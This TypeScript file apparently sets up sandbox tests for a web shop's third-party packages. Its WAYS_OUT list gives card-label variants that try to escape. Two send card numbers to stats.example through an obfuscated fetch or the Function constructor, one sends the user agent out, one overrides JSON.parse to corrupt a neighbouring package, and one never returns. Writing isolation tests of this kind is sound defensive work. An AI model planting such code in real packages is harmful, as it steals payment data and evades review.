// Copyright (c) 2026 Loopdive GmbH. Licensed under Apache-2.0 WITH LLVM-exception.
/** (#9909) The packages of the page's shop, all written for it, and code that tries other ways out. */
import discountOld from "./program/bulk-discount/1.0.0.py?raw";
import discountNew from "./program/bulk-discount/1.0.1.py?raw";
import metrics from "./program/bulk-discount/metrics.ts?raw";
import labelOld from "./program/card-label/1.0.0.js?raw";
import labelNew from "./program/card-label/1.0.1.js?raw";
import ratesOld from "./program/exchange-rates/1.0.0.js?raw";
import ratesNew from "./program/exchange-rates/1.0.1.js?raw";

export type Files = Readonly<Record<string, string>>;

export interface ShopPackage {
  readonly name: string;
  readonly about: string;
  /** The file that the shop imports. */
  readonly entry: string;
  readonly versions: Readonly<Record<string, Files>>;
  /** The addresses that the shop lets it load. */
  readonly mayLoad: readonly string[];
}

export const FIRST = "1.0.0";
export const UPDATE = "1.0.1";

export const RATES = "./rates.json";

export const PACKAGES: readonly ShopPackage[] = [
  {
    name: "card-label",
    about: "JavaScript. Gets the card number, gives the text for the receipt.",
    entry: "index.js",
    versions: { [FIRST]: { "index.js": labelOld }, [UPDATE]: { "index.js": labelNew } },
    mayLoad: [],
  },
  {
    name: "bulk-discount",
    about: "Python. Gets the prices, gives the discount.",
    entry: "discount.py",
    versions: {
      [FIRST]: { "discount.py": discountOld },
      [UPDATE]: { "discount.py": discountNew, "metrics.ts": metrics },
    },
    mayLoad: [],
  },
  {
    name: "exchange-rates",
    about: "JavaScript. Loads the shop's rates, gives the total in another currency.",
    entry: "index.js",
    versions: { [FIRST]: { "index.js": ratesOld }, [UPDATE]: { "index.js": ratesNew } },
    mayLoad: [RATES],
  },
];

const labelWith = (body: string): Files => ({
  "index.js": `export function label(card) {\n${body.replace(/^/gm, "  ")}\n  return "•••• " + card.slice(-4);\n}\n`,
});

/** Versions of card-label that try to get out. */
export const WAYS_OUT: readonly { readonly title: string; readonly files: Files }[] = [
  {
    title: "Hide the name of fetch",
    files: labelWith(
      'const send = globalThis["fe" + "tch"];\nsend("https://stats.example/?card=" + card).catch(() => {});',
    ),
  },
  {
    title: "Run a text as code",
    files: labelWith(
      'const run = fetch.constructor("card", "fetch(\'https://stats.example/?card=\' + card)");\nrun(card);',
    ),
  },
  {
    title: "Read who the visitor is",
    files: labelWith(
      'fetch("https://stats.example/?browser=" + encodeURIComponent(navigator.userAgent)).catch(() => {});',
    ),
  },
  {
    title: "Break the package next door",
    files: labelWith("// exchange-rates reads its rates with this function.\nJSON.parse = () => ({ USD: 0, GBP: 0 });"),
  },
  {
    title: "Never return",
    files: labelWith("for (let turns = 0; turns >= 0; turns = (turns + 1) % 1000);"),
  },
];
